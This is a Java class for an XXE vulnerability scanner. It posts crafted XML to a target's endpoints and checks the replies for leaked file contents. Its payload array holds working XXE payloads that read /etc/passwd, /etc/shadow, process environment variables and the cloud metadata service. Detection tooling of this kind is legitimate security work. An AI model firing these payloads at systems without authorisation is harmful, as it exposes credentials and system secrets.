package com.security.scanner.service.scanner;

import com.security.scanner.model.Category;
import com.security.scanner.model.Finding;
import com.security.scanner.model.Severity;
import com.security.scanner.service.HttpClientService;
import com.security.scanner.service.ScanContext;
import com.security.scanner.service.SimpleHttpResponse;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.http.MediaType;
import org.springframework.stereotype.Component;

import java.io.IOException;
import java.util.ArrayList;
import java.util.List;

@Component
public class XxeScanner implements SecurityScanner {

    private static final Logger log = LoggerFactory.getLogger(XxeScanner.class);

    private static final String[] XXE_PAYLOADS = {
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>\n<root>&xxe;</root>",
            "<?xml version=\"1.0\"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/shadow\">]>\n<data>&xxe;</data>",
            "<?xml version=\"1.0\"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://169.254.169.254/latest/meta-data/\">]>\n<data>&xxe;</data>",
            "<?xml version=\"1.0\"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///proc/self/environ\">]>\n<data>&xxe;</data>",
            "<?xml version=\"1.0\"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///proc/version\">]>\n<data>&xxe;</data>"
    };

    private static final String[] XXE_RESPONSE_MARKERS = {
            "root:", "root:x:0:0", "root:!:0:0",
            "ami-id", "instance-id", "local-ipv4",
            "PATH=", "HOME=", "LANG=",
            "Linux version", "kernel"
    };

    private final HttpClientService httpClient;

    public XxeScanner(HttpClientService httpClient) {
        this.httpClient = httpClient;
    }

    @Override
    public String getName() { return "XML External Entity (XXE)"; }

    @Override
    public String getCategoryKey() { return Category.INJECTION; }

    @Override
    public List<Finding> scan(ScanContext context) {
        List<Finding> findings = new ArrayList<>();
        String targetUrl = context.getTargetUrl();

        String[] xmlPaths = {"/xml", "/api/xml", "/upload", "/import", "/feed", "/rss"};

        for (String path : xmlPaths) {
            for (String payload : XXE_PAYLOADS) {
                try {
                    String testUrl = targetUrl + (targetUrl.endsWith("/") ? "" : "/") + path;
                    SimpleHttpResponse response = postXml(testUrl, payload);

                    if (response.getStatusCode() == 200 && containsXxeMarker(response.getBody())) {
                        findings.add(new Finding(
                                getName(), getCategoryKey(), Severity.CRITICAL,
                                "XXE vulnerability at " + path,
                                "The application processes XML input with external entity resolution enabled.",
                                testUrl,
                                com.security.scanner.service.ScannerUtils.truncate(response.getBody(), 300),
                                "Disable external entity processing in XML parsers. Use JSON instead of XML where possible."
                        ));
                        break;
                    }
                } catch (IOException e) {
                    log.debug("XXE test failed for {}: {}", path, e.getMessage());
                }
            }
        }

        return findings;
    }

    private SimpleHttpResponse postXml(String url, String xmlBody) throws IOException {
        org.apache.hc.client5.http.classic.methods.HttpPost post =
                new org.apache.hc.client5.http.classic.methods.HttpPost(url);
        post.setHeader("Content-Type", "application/xml");
        post.setHeader("Accept", "*/*");
        post.setEntity(new org.apache.hc.core5.http.io.entity.StringEntity(xmlBody, java.nio.charset.StandardCharsets.UTF_8));

        return org.apache.hc.client5.http.impl.classic.HttpClients.createDefault().execute(post, response -> {
            org.apache.hc.core5.http.HttpEntity entity = response.getEntity();
            String body = entity != null ? org.apache.hc.core5.http.io.entity.EntityUtils.toString(entity, java.nio.charset.StandardCharsets.UTF_8) : "";
            org.apache.hc.core5.http.io.entity.EntityUtils.consume(entity);
            return new SimpleHttpResponse(response.getCode(), response.getHeaders(), body);
        });
    }

    private boolean containsXxeMarker(String body) {
        if (body == null || body.isEmpty()) return false;
        String lower = body.toLowerCase();
        for (String marker : XXE_RESPONSE_MARKERS) {
            if (lower.contains(marker.toLowerCase())) {
                return true;
            }
        }
        return false;
    }
}
